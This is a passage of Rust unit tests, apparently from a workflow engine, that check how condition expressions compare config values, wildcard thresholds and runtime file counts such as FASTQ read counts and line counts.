        evaluate_condition_verdict_for_test("'x' == {wildcard.s}", &config, &combo, &deferred),
        "deferred"
    );
    assert_eq!(
        evaluate_condition_verdict_for_test(
            "{config.a} == {wildcard.s}",
            &config,
            &combo,
            &deferred
        ),
        "deferred"
    );
    assert_eq!(
        evaluate_condition_verdict_for_test("{wildcard.k} == 'b'", &config, &combo, &deferred),
        "yes"
    );

    // Runtime file atoms on the right of a comparison swap into their
    // canonical left-hand position: a 3-record FASTQ file (12 lines).
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(
        dir.path().join("reads.fq"),
        "@r1\nACGT\n+\nIIII\n@r2\nTGCA\n+\nIIII\n@r3\nAAAA\n+\nIIII\n",
    )
    .unwrap();
    std::fs::write(dir.path().join("lines.txt"), "a\nb\nc\nd\ne\n").unwrap();
    let empty = HashMap::new();
    for (expr, expected) in [
        ("2 < reads_count('reads.fq')", true),
        ("3 == reads_count('reads.fq')", true),
        ("3 > reads_count('reads.fq')", false),
        ("5 == wc_lines('lines.txt')", true),
        ("5 <= wc_lines('lines.txt')", true),
    ] {
        assert_eq!(
            evaluate_condition_with_workdir_and_base_dir(
                expr,
                &config,
                &empty,
                Some(dir.path()),
                None
            ),
            expected,
            "runtime comparison mismatch for: {expr}"
        );
    }
}

/// Issue #1717 follow-up: runtime number comparisons (`len`, the runtime
/// file readers) resolve quoted numeric literals, numeric config values
/// (typed or string), and per-instance wildcard thresholds through the same
/// resolver the lint layer uses; a deferred wildcard threshold stays
/// undecided instead of failing closed.
#[test]
fn evaluate_condition_runtime_thresholds_resolve_quoted_config_and_wildcard() {
    use super::process::{evaluate_condition_verdict_for_test, evaluate_condition_with_wildcards};

    let config: HashMap<String, toml::Value> = HashMap::from([
        ("flag".to_string(), toml::Value::Boolean(true)),
        ("min".to_string(), toml::Value::Integer(2)),
        ("max".to_string(), toml::Value::Float(2.5)),
        ("num_str".to_string(), toml::Value::String("2".to_string())),
        ("word".to_string(), toml::Value::String("few".to_string())),
        (
            "sets".to_string(),
            toml::Value::Array(vec![
                toml::Value::String("a".to_string()),
                toml::Value::String("b".to_string()),
            ]),
        ),
        (
            "single".to_string(),
            toml::Value::Array(vec![toml::Value::String("a".to_string())]),
        ),
    ]);
    let mut combo = HashMap::new();
    combo.insert("k".to_string(), "2".to_string());

    let cases: [(&str, bool); 23] = [
        // Quoted numeric literals compare (the per-instance bake form).
        ("len(config.sets) > '1'", true),
        ("len(config.sets) == '2'", true),
        ("len(config.sets) >= \"2\"", true),
        ("len(config.sets) > '3'", false),
        ("len(config.single) >= '1.5'", false),
        ("len(config.sets) == '2.0'", true),
        // Unquoted: decimals and scientific notation.
        ("len(config.sets) > 1.5", true),
        ("len(config.sets) == 2.0", true),
        ("len(config.single) > 1e-3", true),
        // Numeric config thresholds: typed int/float and numeric strings.
        ("len(config.sets) >= config.min", true),
        ("len(config.sets) > {config.min}", false),
        ("len(config.single) < config.max", true),
        ("len(config.sets) == config.num_str", true),
        // Non-numeric thresholds fail closed for every operator.
        ("len(config.sets) != 'few'", false),
        ("len(config.sets) <= config.word", false),
        ("len(config.flag) != '2'", false),
        ("len(config.sets) > config.missing", false),
        // Wildcard thresholds: the per-instance binding is parsed.
        ("len(config.sets) >= wildcard.k", true),
        ("len(config.sets) >= {wildcard.k}", true),
        ("len(config.sets) > wildcard.k", false),
        ("len(config.sets) <= { wildcard.k }", true),
        ("len(config.sets) <= wildcard.missing", false),
        // Booleans have no length, so a numeric threshold still fails closed.
        ("len(config.flag) > '0'", false),
    ];
    for (expr, expected) in cases {
        assert_eq!(
            evaluate_condition_with_wildcards(expr, &config, &combo),
            expected,
            "runtime threshold verdict mismatch for: {expr}"
        );
    }

    // A deferred wildcard threshold is undecided (not false) at plan time.
    let deferred: std::collections::HashSet<String> =
        std::collections::HashSet::from(["s".to_string()]);
    for expr in [
        "len(config.sets) >= {wildcard.s}",
        "len(config.sets) >= wildcard.s",
        "len(config.sets) >= config.min && len(config.sets) >= {wildcard.s}",
    ] {
        assert_eq!(
            evaluate_condition_verdict_for_test(expr, &config, &combo, &deferred),
            "deferred",
            "deferred threshold must stay undecided: {expr}"
        );
    }

    // Runtime file readers share the same threshold resolver, and a missing
    // file still fails closed.
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(
        dir.path().join("reads.fq"),
        "@r1\nACGT\n+\nIIII\n@r2\nTGCA\n+\nIIII\n@r3\nAAAA\n+\nIIII\n",
    )
    .unwrap();
    std::fs::write(dir.path().join("lines.txt"), "a\nb\nc\nd\ne\n").unwrap();
    for (expr, expected) in [
        ("reads_count('reads.fq') == '3'", true),
        ("reads_count('reads.fq') > config.min", true),
        ("reads_count('reads.fq') >= {wildcard.k}", true),
        ("reads_count('reads.fq') > wildcard.k", true),
        ("wc_lines('lines.txt') == '5'", true),
        ("wc_lines('lines.txt') > '5'", false),
        ("file_size('lines.txt') > 0", true),
        ("reads_count('absent.fq') == '3'", false),
        ("reads_count('absent.fq') == 0", false),
    ] {
        assert_eq!(
            evaluate_condition_with_workdir_and_base_dir(
                expr,
                &config,
                &combo,
                Some(dir.path()),
                None
            ),
            expected,
            "runtime reader threshold mismatch for: {expr}"
        );
    }
}
